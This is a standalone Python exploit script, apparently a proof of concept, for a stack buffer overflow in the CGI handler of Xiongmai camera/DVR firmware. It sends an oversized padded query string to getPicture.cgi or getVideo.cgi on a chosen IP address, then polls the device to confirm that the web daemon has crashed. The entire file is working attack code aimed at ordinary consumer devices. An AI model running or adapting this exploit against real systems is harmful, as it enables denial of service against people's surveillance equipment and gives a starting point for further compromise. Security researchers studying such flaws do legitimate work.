import argparse
import socket
import sys
import time

DEFAULT_TIMEOUT = 12.0
CGI_PATHS = ("/cgi-bin/getPicture.cgi", "/cgi-bin/getVideo.cgi")


def build_request(host: str, path: str, filler: int) -> bytes:
    """A GET whose query string is padded to drive the memcpy length up."""
    query = "?A=" + ("A" * max(0, filler))
    request = (
        "GET %s%s HTTP/1.0\r\n"
        "Host: %s\r\n"
        "Connection: close\r\n"
        "\r\n"
        % (path, query, host)
    )
    return request.encode()


def send(host: str, port: int, payload: bytes, timeout: float):
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
    except OSError as exc:
        return b"", str(exc)
    sock.settimeout(timeout)
    buf = b""
    try:
        sock.sendall(payload)
        while len(buf) < 200_000:
            chunk = sock.recv(16384)
            if not chunk:
                break
            buf += chunk
        return buf, None
    except Exception as exc:
        return buf, str(exc)
    finally:
        try:
            sock.close()
        except OSError:
            pass


def liveness(host: str, port: int, timeout: float = 8.0) -> str:
    reply, err = send(host, port,
                      ("GET / HTTP/1.0\r\nHost: %s\r\n\r\n" % host).encode(),
                      timeout)
    if err and not reply:
        return "DEAD (%s)" % err
    body = reply.partition(b"\r\n\r\n")[2]
    return "ALIVE (%d bytes)" % len(body) if body else "EMPTY"


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description="Xiongmai 2026-build CGI stack overflow PoC")
    ap.add_argument("target", help="ip or ip:port")
    ap.add_argument("--path", default=CGI_PATHS[0],
                    help="CGI path (default: %(default)s)")
    ap.add_argument("--size", type=int, default=12400,
                    help="query padding bytes (default 12400, which clears "
                         "s[4096] + v18[8196])")
    ap.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT)
    ap.add_argument("--watch", type=int, default=60,
                    help="seconds to poll after the request")
    ap.add_argument("--no-verify", action="store_true")
    args = ap.parse_args(argv)

    if ":" in args.target:
        host, _, port_s = args.target.rpartition(":")
        try:
            port = int(port_s)
        except ValueError:
            sys.exit("[!] bad port in %r" % args.target)
    else:
        host, port, = args.target, 80

    print("[*] target %s:%d" % (host, port))
    print("[*] path   %s" % args.path)
    print("[*] pad    %d bytes (s[4096] + v18[8196] = 12292)" % args.size)
    print()

    if not args.no_verify:
        print("    before : %s" % liveness(host, port, args.timeout))

    payload = build_request(host, args.path, args.size)
    print("    sending %d bytes..." % len(payload))
    reply, err = send(host, port, payload, args.timeout)

    if err and not reply:
        print("[!] send failed: %s" % err)
        return 2
    if reply:
        status = reply.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        body = reply.partition(b"\r\n\r\n")[2]
        print("    reply  : %s | %d bytes" % (status, len(body)))
        if b"400" in status.encode():
            print("    (400 = handler rejected the request before the memcpy)")

    if args.no_verify:
        return 0

    print("\n    polling...")
    went_down = False
    start = time.time()
    while time.time() - start < args.watch:
        state = liveness(host, port, args.timeout)
        print("    +%3ds  %s" % (int(time.time() - start), state))
        if state.startswith(("DEAD", "EMPTY")):
            went_down = True
            break
        time.sleep(10)

    print()
    if went_down:
        print("[+] daemon stopped answering - consistent with a stack overflow")
        return 0
    print("[-] survived. Either off_914E64 is null, the CGI route is not "
          "registered on this build, or the copy landed short of the frame.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
